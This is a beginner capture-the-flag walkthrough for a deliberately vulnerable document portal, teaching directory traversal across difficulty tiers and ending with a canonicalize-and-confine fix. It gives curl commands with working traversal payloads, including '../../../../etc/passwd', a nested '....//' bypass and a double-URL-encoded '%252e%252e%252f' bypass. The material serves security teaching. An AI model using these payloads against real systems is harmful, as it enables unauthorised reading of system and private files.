# Lab 14 — Basic Directory Traversal ("Docket") · Full Walkthrough

> Beginner-friendly. Each tier is solvable; `impossible` is the secure reference with no bypass.
> The flag is `FLAG{...}` (per-instance random). Placeholders below read `FLAG{...}`.

---

## 1. The concept (in plain words)

Docket is a document portal. When you open a document it calls
`GET /api/read?path=welcome.txt`, and the server reads that file out of its **document root** (a
folder like `/tmp/docket/docs`) and sends it back. The bug: the server builds the file path by
gluing your `path` onto the document root **without checking that the result stays inside it**. So
`../` ("go up one folder") lets you climb *out* of the document root and read files you shouldn't —
**directory (path) traversal**.

**Analogy:** you ask a librarian for "shelf 3, book 2" and they fetch it. But if you say "shelf 3,
then go out the back door, down the hall, into the vault" — and they just *follow the directions* —
you've read something off-limits. `../` is "out the back door."

The flag is stored in a **private folder next to the public docs** — at `../private/flag.txt`
(and, like any traversal, `../../../../etc/passwd` is readable too). Recon tip: `/robots.txt`
mentions the `private/` area.

## 2. The key technique

Every tier is beaten by sending a `path` that resolves to `../private/flag.txt` **outside** the doc
root. What changes per tier is how the payload is encoded to get past the filter:

- **low** — plain `../`.
- **medium** — the app strips `../`, but only once → **nest** it: `....//`.
- **high** — the strip is recursive, but the app decodes twice → **double-URL-encode**.
- **impossible** — the path is canonicalized and confined; nothing escapes.

## 3. Setup

Launch Lab 14, open the lab URL, sign in with **`demo` / `demo123`**. The **Read a document** panel
has a `path` field that goes straight into `?path=…`; the sidebar lists the public docs. Terminal:

```bash
B="http://localhost:XXXXX"                       # your lab URL
curl -s -c jar -X POST "$B/api/login" -H 'content-type: application/json' \
  --data '{"username":"demo","password":"demo123"}'
read() { curl -s -b jar "$B/api/read?path=$1"; } # $1 goes into the query verbatim
read welcome.txt                                  # a normal read
```

## 4. Low — no validation

**What's going on:** your `path` is joined to the document root and read as-is. Climb out with `../`.

**Browser way:** in the `path` field type `../private/flag.txt` and click **Read**. The file's
contents — the flag — appear, and the FlagBanner lights.

**Terminal way:**

```bash
read ../private/flag.txt
# {"ok":true,"path":"../private/flag.txt","content":"FLAG{...}\n"}
read ../../../../etc/passwd     # arbitrary read also works — this is real traversal
```

**Lesson:** never read a path built from user input without confining it.

## 5. Medium — it strips `../` (but only once)

**What's going on:** the server removes `../` from your path before using it. The plain payload is
defused:

```bash
read ../private/flag.txt
# {"ok":false,"message":"No such document."}   ← "../" was stripped → it looked inside the doc root
```

But the strip runs a **single pass**, so if you **nest** the sequence, removing the inner one leaves
a working one behind: `....//` → (remove the middle `../`) → `../`.

**Browser / terminal:**

```bash
read ....//private/flag.txt
# {"ok":true,...,"content":"FLAG{...}\n"}
```

(`....//` = `.` `.` `.` `.` `/` `/`; the stripper finds `../` in the middle, deletes it, and you're
left with `../private/flag.txt`.)

**Lesson:** blocklisting `../` is leaky — a single non-recursive pass is trivially nested around.

## 6. High — recursive strip, but a double-decode bug

**What's going on:** now the strip repeats until no `../` remains, so `....//` collapses to nothing:

```bash
read ....//private/flag.txt
# {"ok":false,"message":"No such document."}   ← recursively stripped
```

But the code then **decodes the path a second time**. Your query is already URL-decoded once by the
web framework; the app decodes it *again*. So if you **double-URL-encode** the payload, no literal
`../` ever exists for the stripper to see — and the extra decode brings it back:

- `.` → `%2e`, `/` → `%2f`, so `../` → `%2e%2e%2f`. Encode *that* again: `%252e%252e%252f`.
- The framework decodes `%252e%252e%252f` → `%2e%2e%2f` (no `../` for the stripper).
- The app's extra `decodeURIComponent` turns `%2e%2e%2f` → `../` → traversal.

**Browser / terminal:**

```bash
read %252e%252e%252fprivate%252fflag.txt
# {"ok":true,...,"content":"FLAG{...}\n"}
```

**Lesson:** decode **once**, at the edge — decoding again after validating re-opens everything the
filter just closed (the classic "double decode").

## 7. Impossible — the real fix

Set the tier to `impossible`; every payload above returns:

```bash
read %252e%252e%252fprivate%252fflag.txt
# HTTP 403 {"ok":false,"message":"Path escapes the document root."}
```

What it does — **canonicalize, then confine**:

```js
const abs = path.resolve(ROOT, decodeURIComponent(userPath)); // resolve ".." fully, once
if (abs !== ROOT && !abs.startsWith(ROOT + path.sep)) return reject(403);
```

- **`path.resolve`** collapses all the `..`/`.` into one real absolute path — no string tricks
  survive it.
- The confinement check requires the result to be the root itself or start with **`ROOT + path.sep`**
  (the trailing separator matters: without it, a sibling like `/tmp/docket/docs_private` would
  wrongly pass a `startsWith('/tmp/docket/docs')` prefix check).

Even better in production: don't accept a path at all — map a document **id** to a known file from an
**allowlist**, and store user files outside the web root entirely.

The lesson in one line: **never concatenate user input into a file path — canonicalize first, then
verify the result is inside an allowed base (or serve only an allowlist).** Stripping `../` is a
denylist, and denylists leak.

## 8. Glossary

- **Directory / path traversal** — using `../` (or encodings of it) to read/write files outside the
  intended directory. CWE-22.
- **Document root / base directory** — the folder an app is supposed to serve files from.
- **`../` (dot-dot-slash)** — "parent directory"; chaining it climbs up the filesystem.
- **Canonicalize** — resolve a path to its one true absolute form (`path.resolve` / realpath),
  collapsing `.`/`..` so no textual trick remains.
- **Confinement check** — after canonicalizing, verify the path is inside an allowed base
  (`resolved.startsWith(base + separator)`), not a plain prefix (which a sibling name can defeat).
- **URL decoding / double decoding** — `%2e` → `.`, `%2f` → `/`. Decoding a value more than once
  (e.g. framework + app) lets a double-encoded `%252e%252e%252f` become `../` after validation.
- **Allowlist** — serve only an explicit set of known files/ids instead of an arbitrary path. The
  robust fix.
